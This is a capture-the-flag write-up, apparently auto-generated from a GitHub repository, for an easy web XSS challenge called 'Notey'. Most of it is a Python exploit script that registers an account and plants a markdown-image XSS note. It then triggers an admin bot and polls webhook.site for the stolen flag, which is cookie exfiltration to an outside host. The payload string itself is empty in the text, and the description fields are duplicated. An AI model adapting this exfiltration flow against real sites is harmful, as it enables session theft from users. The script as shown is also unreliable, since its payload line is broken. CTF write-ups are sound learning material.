# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACDA9138101F1519`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/notey_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/notey_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Name: Notey Category: Web Difficulty: Easy Instance: http://ctf.vulnbydefault.com:36760 Flag format: VBD{...}

## Concept

Name: Notey Category: Web Difficulty: Easy Instance: http://ctf.vulnbydefault.com:36760 Flag format: VBD{...}

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit Script
- Exploit Script (command 2)

## Tools

python

## Phases

### exploitation: Exploit Script

Saved as: 1. ctf/notey-web/exploit_notey.py Run:

```python
import json
import re
import secrets
import string
import time
import requests

BASE = "http://ctf.vulnbydefault.com:36760"

s = requests.Session()

def rand(n=8):
    return ''.join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(n))

def must(cond, msg):
    if not cond:
        raise RuntimeError(msg)

username = f"<REDACTED_FLAG>"
password = f"<REDACTED_FLAG>"
print(f"[*] Target: {BASE}")
print(f"[*] User: {username}")

# 1) signup
r = s.post(f"{BASE}/api/auth/signup", json={"username": username, "password": password}, timeout=20)
r.raise_for_status()
must(r.status_code == 200, f"Signup failed: {r.text}")
print("[+] Signup ok")

# 2) signin
r = s.post(f"{BASE}/api/auth/signin", json={"username": username, "password": password}, timeout=20)
r.raise_for_status()
must(r.status_code == 200, f"Signin failed: {r.text}")
attacker_token = s.cookies.get("session")
must(attacker_token, "No session cookie after signin")
print("[+] Signin ok, got session token")

# 3) webhook token
wr = requests.post("https://webhook.site/token", timeout=20)
wr.raise_for_status()
token = <REDACTED_SECRET>"uuid"]
hook_url = f"https://webhook.site/{token}"
print(f"[+] Webhook token: <REDACTED_SECRET>")

# 4) XSS payload via markdown image URL injection
payload = f""

r = s.post(
    f"{BASE}/api/notes",
    json={"title": "xss-exfil", "content": payload},
    timeout=20,
)
r.raise_for_status()
note_id = r.json().get("id")
must(note_id, "No note id returned")
print(f"[+] Created malicious note: {note_id}")

# 5) report to bot
r = s.post(f"{BASE}/api/visit", data={"noteId": note_id}, timeout=20)
r.raise_for_status()
print(f"[+] Reported note to bot: {r.text[:120]}")

# 6) poll webhook and parse flag
flag = None
for _ in range(20):
    time.sleep(2)
    lr = requests.get(f"https://webhook.site/token/{token}/requests", timeout=20)
    lr.raise_for_status()
    data = lr.json().get("data", [])
    if not data:
        continue

    for req in data:
        query = req.get("query", {}) or {}
        c = query.get("c")
        if c:
            m = re.search(r"VBD\{[^}]+\}", c)
            if m:
                flag = m.group(0)
                break
    if flag:
        break

if not flag:
    raise RuntimeError("Failed to retrieve flag from webhook requests")

print(f"\n[FLAG] {flag}")
```

### exploitation: Exploit Script (command 2)

Saved as: 1. ctf/notey-web/exploit_notey.py Run:

```bash
C:/Users/ctf/python.exe "c:\Users\ctf\exploit_notey.py"
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/notey_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/notey_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
